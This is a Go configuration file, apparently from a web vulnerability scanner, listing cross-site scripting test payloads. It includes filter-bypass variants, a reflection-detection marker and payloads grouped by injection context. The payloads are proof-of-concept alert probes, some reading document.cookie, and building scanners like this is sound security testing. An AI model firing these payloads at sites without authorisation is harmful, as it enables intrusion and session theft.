// Package config: xss.go XSS 攻击向量列表。
package config

// XSSVectors XSS 测试向量
var XSSVectors = []string{
	"<script>alert(1)</script>",
	"<script>alert(document.cookie)</script>",
	"<img src=x onerror=alert(1)>",
	"<img src=x onerror=alert(document.cookie)>",
	"<svg onload=alert(1)>",
	"<svg onload=alert(document.cookie)>",
	"<body onload=alert(1)>",
	"<iframe src=javascript:alert(1)>",
	"<iframe src=javascript:alert(document.cookie)>",
	"javascript:alert(1)",
	"\"><script>alert(1)</script>",
	"'><script>alert(1)</script>",
	"><script>alert(1)</script>",
	"<scr<script>ipt>alert(1)</scr</script>ipt>",
	"<script src=data:,alert(1)>",
	"<input onfocus=alert(1) autofocus>",
	"<select onfocus=alert(1) autofocus>",
	"<textarea onfocus=alert(1) autofocus>",
	"<keygen onfocus=alert(1) autofocus>",
	"<a href=javascript:alert(1)>click</a>",
	"<details open ontoggle=alert(1)>",
	"<marquee onstart=alert(1)>",
	"<video src=x onerror=alert(1)>",
	"<audio src=x onerror=alert(1)>",
	"<object data=javascript:alert(1)>",
	"<embed src=javascript:alert(1)>",
	"<form action=javascript:alert(1)><input type=submit>",
	"<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
	"<svg><script>alert(1)</script></svg>",
	"%3Cscript%3Ealert(1)%3C/script%3E",
}

// XSSFilterBypass XSS 过滤绕过 Payload
var XSSFilterBypass = []string{
	"<ScRiPt>alert(1)</ScRiPt>",
	"<SCRIPT>alert(1)</SCRIPT>",
	"<script/x>alert(1)</script>",
	"<script>alert(1)<!--</script>",
	"<img src=x:alert(alt) onerror=eval(src) alt=xss>",
	"<svg/onload=alert(1)>",
	"<svg><script>alert(1)</script>",
	"<iframe/src=\"data:text/html,<script>alert(1)</script>\">",
	"<img src=`x`onerror=alert(1)>",
	"<img src=x onerror=`alert(1)`>",
	"<a href=j&#x61;vascript:alert(1)>x</a>",
	"<a href=\"java&Tab;script:alert(1)\">x</a>",
}

// XSSDetectionMark XSS 检测标记（用于响应中查找反射）
var XSSDetectionMark = "xssmarker9k2j3l"

// XSSContextPatterns 不同上下文下的 XSS Payload
var XSSContextPatterns = map[string][]string{
	"html": {
		"<script>alert(1)</script>",
		"<img src=x onerror=alert(1)>",
	},
	"attribute": {
		"\" autofocus onfocus=alert(1) //",
		"' autofocus onfocus=alert(1) //",
		"\"><script>alert(1)</script>",
	},
	"javascript": {
		"';alert(1);//",
		"\";alert(1);//",
		"</script><script>alert(1)</script>",
	},
	"url": {
		"javascript:alert(1)",
		"data:text/html,<script>alert(1)</script>",
	},
}
